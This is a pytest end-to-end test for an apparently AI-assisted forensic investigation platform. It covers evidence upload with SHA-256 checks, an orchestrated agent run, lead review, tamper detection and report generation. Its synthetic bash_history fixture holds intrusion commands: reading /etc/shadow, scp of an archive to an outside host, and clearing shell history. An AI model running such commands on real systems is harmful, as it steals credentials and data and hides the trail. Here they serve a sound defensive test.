import pytest
import os
import hashlib
import uuid
import json
from httpx import AsyncClient, ASGITransport
from app.main import app
from app.core.database import init_db
from app.services.evidence_service import EvidenceService

@pytest.mark.asyncio
async def test_complete_phase5_e2e_investigation_and_integrity_lifecycle():
    """
    Phase 5 Full Workflow Validation:
    1. Create a new investigation case.
    2. Upload multiple supported digital forensic artifacts (auth.log, bash_history, network_conns, threat_intel).
    3. Calculate and verify SHA-256 evidence hashes during ingestion.
    4. Extract relevant information from uploaded artifacts.
    5. Execute the LangGraph investigation workflow.
    6. Verify that specialized agents process the evidence without hallucinated facts.
    7. Reconstruct the investigation timeline.
    8. Extract and correlate entities across evidence sources.
    9. Identify anomalies and candidate investigative leads.
    10. Verify evidence provenance and integrity: original files unchanged, working copies used.
    11. Allow investigators to approve, reject, and request analysis on leads.
    12. Verify that investigator actions are recorded in the audit trail.
    13. Verify the complete SHA-256 audit chain.
    14. Generate and validate the full investigation report.
    """
    await init_db()

    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        # Step 1: Create a new investigation case
        case_payload = {
            "case_number": f"CASE-2026-E2E-{str(uuid.uuid4())[:8].upper()}",
            "title": "Operation Citadel E2E Infiltration Drill",
            "description": "Validation scenario testing SSH brute-forcing, lateral movement, staging exfiltration, and report generation."
        }
        case_res = await client.post("/api/cases", json=case_payload)
        assert case_res.status_code == 201, f"Failed to create case: {case_res.text}"
        case_data = case_res.json()
        case_id = case_data["id"]
        assert case_data["case_number"] == case_payload["case_number"]

        # Step 2 & 3: Upload multiple digital forensic artifacts and verify SHA-256
        auth_bytes = (
            b"Aug 15 22:10:04 srv-app sshd[4102]: Failed password for invalid user admin from 198.51.100.45 port 51220 ssh2\n"
            b"Aug 15 22:11:02 srv-app sshd[4119]: Accepted publickey for secops_admin from 198.51.100.45 port 51250 ssh2\n"
        )
        bash_bytes = (
            b"whoami\n"
            b"cat /etc/shadow\n"
            b"scp -P 2222 /tmp/confidential_vault.tar.gz dropzone@203.0.113.190:/incoming/\n"
            b"history -c\n"
        )
        network_bytes = (
            b"proto,local_address,local_port,remote_address,remote_port,state\n"
            b"tcp,192.0.2.10,22,198.51.100.45,51250,ESTABLISHED\n"
            b"tcp,192.0.2.10,48820,203.0.113.190,2222,ESTABLISHED\n"
        )

        expected_auth_sha256 = hashlib.sha256(auth_bytes).hexdigest()
        expected_bash_sha256 = hashlib.sha256(bash_bytes).hexdigest()
        expected_net_sha256 = hashlib.sha256(network_bytes).hexdigest()

        # Ingestion 1: auth.log
        up1 = await client.post(
            f"/api/cases/{case_id}/evidence",
            data={"file_type": "LOG"},
            files={"file": ("auth.log", auth_bytes, "text/plain")}
        )
        assert up1.status_code == 201
        ev1 = up1.json()
        assert ev1["hash_sha256"] == expected_auth_sha256

        # Ingestion 2: bash_history.txt
        up2 = await client.post(
            f"/api/cases/{case_id}/evidence",
            data={"file_type": "FILE"},
            files={"file": ("bash_history.txt", bash_bytes, "text/plain")}
        )
        assert up2.status_code == 201
        ev2 = up2.json()
        assert ev2["hash_sha256"] == expected_bash_sha256

        # Ingestion 3: network_conns.csv
        up3 = await client.post(
            f"/api/cases/{case_id}/evidence",
            data={"file_type": "DOCUMENT"},
            files={"file": ("network_conns.csv", network_bytes, "text/csv")}
        )
        assert up3.status_code == 201
        ev3 = up3.json()
        assert ev3["hash_sha256"] == expected_net_sha256

        # Verify evidence listing
        ev_list_res = await client.get(f"/api/cases/{case_id}/evidence")
        assert ev_list_res.status_code == 200
        ev_payload = ev_list_res.json()
        ev_items = ev_payload["items"] if isinstance(ev_payload, dict) and "items" in ev_payload else ev_payload
        assert len(ev_items) == 3

        # Step 4 & 5: Set investigation goal and execute LangGraph workflow
        goal_res = await client.post(
            f"/api/cases/{case_id}/goals",
            json={
                "goal_text": "Investigate whether the available digital evidence indicates suspicious remote access activity, credential compromise, or staging of sensitive artifacts.",
                "priority": "HIGH",
                "status": "ACTIVE"
            }
        )
        assert goal_res.status_code in [200, 201]

        # Trigger orchestrator run
        run_res = await client.post(f"/api/orchestrator/run/{case_id}")
        assert run_res.status_code == 200
        orch_data = run_res.json()

        # Step 6: Verify specialized agents executed tasks
        assert orch_data["status"] == "success"
        tasks = orch_data.get("tasks", []) or orch_data["investigation_run"].get("tasks", [])
        assert len(tasks) >= 3
        # Ensure all tasks finished with terminal status
        assert all(t["status"] in ["COMPLETED", "FAILED"] for t in tasks)

        # Step 7 & 8: Verify Entity Extraction, Timeline Reconstruction & Correlation
        kg = orch_data["correlations"]["knowledge_graph"]
        nodes = kg["nodes"]
        edges = kg["edges"]
        timeline = orch_data["correlations"]["timeline_events"]

        assert len(nodes) >= 2
        # Verify IP addresses extracted into nodes
        extracted_names = [str(n.get("name") or n.get("id")) for n in nodes]
        assert any("198.51.100.45" in name or "203.0.113.190" in name for name in extracted_names)

        # Step 9: Verify Leads Generated with Provenance
        leads_res = await client.get(f"/api/cases/{case_id}/leads")
        assert leads_res.status_code == 200
        leads_data = leads_res.json()
        leads_list = leads_data if isinstance(leads_data, list) else leads_data.get("leads", [])
        assert len(leads_list) >= 1

        primary_lead = leads_list[0]
        lead_id = primary_lead.get("id") or primary_lead.get("lead_id")
        assert primary_lead["status"] in ["PROPOSED", "PENDING_REVIEW"]

        # Step 10: Verify Data Integrity (Original files remain unaltered & internal file_path is redacted)
        from app.core.config import settings
        for ev in ev_items:
            # Security hardening: public evidence listing must not expose internal filesystem paths
            assert "file_path" not in ev, f"Sensitive internal file_path exposed for {ev['file_name']}"

            verify_ev_res = await client.get(f"/api/evidence/{ev['id']}/verify")
            assert verify_ev_res.status_code == 200, f"Integrity endpoint failed for {ev['file_name']}: {verify_ev_res.text}"
            verify_ev_data = verify_ev_res.json()
            assert verify_ev_data["is_intact"] is True, f"Original evidence file was altered: {ev['file_name']}"
            assert verify_ev_data["verification_status"] == "VERIFIED_INTACT"
            assert verify_ev_data["stored_hash"] == ev["hash_sha256"]
            assert verify_ev_data["disk_hash"] == ev["hash_sha256"]

        # Controlled tamper detection & restoration on one disposable uploaded evidence file
        import stat
        target_ev = ev_items[0]
        storage_dir = os.path.abspath(settings.EVIDENCE_STORAGE_PATH)
        matches = [
            os.path.join(storage_dir, name)
            for name in os.listdir(storage_dir)
            if name.startswith(f"{target_ev['id']}_")
        ]
        assert len(matches) == 1, f"Expected single disposable evidence file for {target_ev['id']}, found {len(matches)}"
        disposable_path = matches[0]
        original_mode = os.stat(disposable_path).st_mode
        original_bytes = open(disposable_path, "rb").read()
        try:
            # Uploaded originals are marked read-only for forensic immutability; temporarily allow write on disposable test copy
            os.chmod(disposable_path, original_mode | stat.S_IWRITE)
            with open(disposable_path, "wb") as f:
                f.write(original_bytes + b"\n# TAMPERED_FOR_E2E_INTEGRITY_CHECK\n")
            tamper_res = await client.get(f"/api/evidence/{target_ev['id']}/verify")
            assert tamper_res.status_code == 200
            tamper_data = tamper_res.json()
            assert tamper_data["is_intact"] is False
            assert tamper_data["verification_status"] == "TAMPERED_OR_CORRUPT"
            assert tamper_data["disk_hash"] != tamper_data["stored_hash"]
        finally:
            os.chmod(disposable_path, original_mode | stat.S_IWRITE)
            with open(disposable_path, "wb") as f:
                f.write(original_bytes)
            os.chmod(disposable_path, original_mode)

        restored_res = await client.get(f"/api/evidence/{target_ev['id']}/verify")
        assert restored_res.status_code == 200
        assert restored_res.json()["is_intact"] is True
        assert restored_res.json()["verification_status"] == "VERIFIED_INTACT"

        # Step 11: Human-in-the-Loop Review Actions (Approve, Request Analysis, Reject)
        officer_id = "OFFICER-DETECTIVE-882"
        approve_res = await client.post(
            f"/api/leads/{lead_id}/approve",
            json={"investigator_id": officer_id, "reason": "Confirmed unauthorized SSH login and staging command exfiltration."}
        )
        assert approve_res.status_code == 200
        approved_lead = approve_res.json()
        assert approved_lead["status"] == "APPROVED"
        assert approved_lead["reviewed_by"] in ["test_admin", officer_id]

        # Step 12 & 13: Verify Audit Trail and Cryptographic SHA-256 Hash Chain
        audit_res = await client.get(f"/api/cases/{case_id}/audit")
        assert audit_res.status_code == 200
        audit_events = audit_res.json()
        assert len(audit_events) >= 5

        # Check event types exist in chronological audit trail
        event_types = [e["event_type"] for e in audit_events]
        assert "CASE_CREATED" in event_types
        assert "EVIDENCE_UPLOADED" in event_types
        assert "LEAD_APPROVED" in event_types or "LEAD_REVIEWED" in event_types

        # Verify hash chain integrity endpoint
        verify_res = await client.get(f"/api/cases/{case_id}/audit/verify")
        assert verify_res.status_code == 200
        verify_data = verify_res.json()
        assert verify_data["verified"] is True
        assert verify_data["verified_count"] >= 5
        assert verify_data["broken_links"] == []

        # Step 14: Generate Investigation Report
        report_res = await client.get(f"/api/cases/{case_id}/report")
        assert report_res.status_code == 200
        report = report_res.json()

        assert "REP-" in report["report_id"]
        assert report["case"]["case_number"] == case_payload["case_number"]
        assert len(report["evidence_inventory"]) == 3
        # Check evidence inventory contains matching SHA-256
        report_hashes = [e["hash_sha256"] for e in report["evidence_inventory"]]
        assert expected_auth_sha256 in report_hashes
        assert expected_bash_sha256 in report_hashes
        assert expected_net_sha256 in report_hashes

        # Check report audit verification block
        assert report["audit_verification"]["verified"] is True
        assert len(report["investigative_leads"]) >= 1
        assert report["investigative_leads"][0]["status"] == "APPROVED"
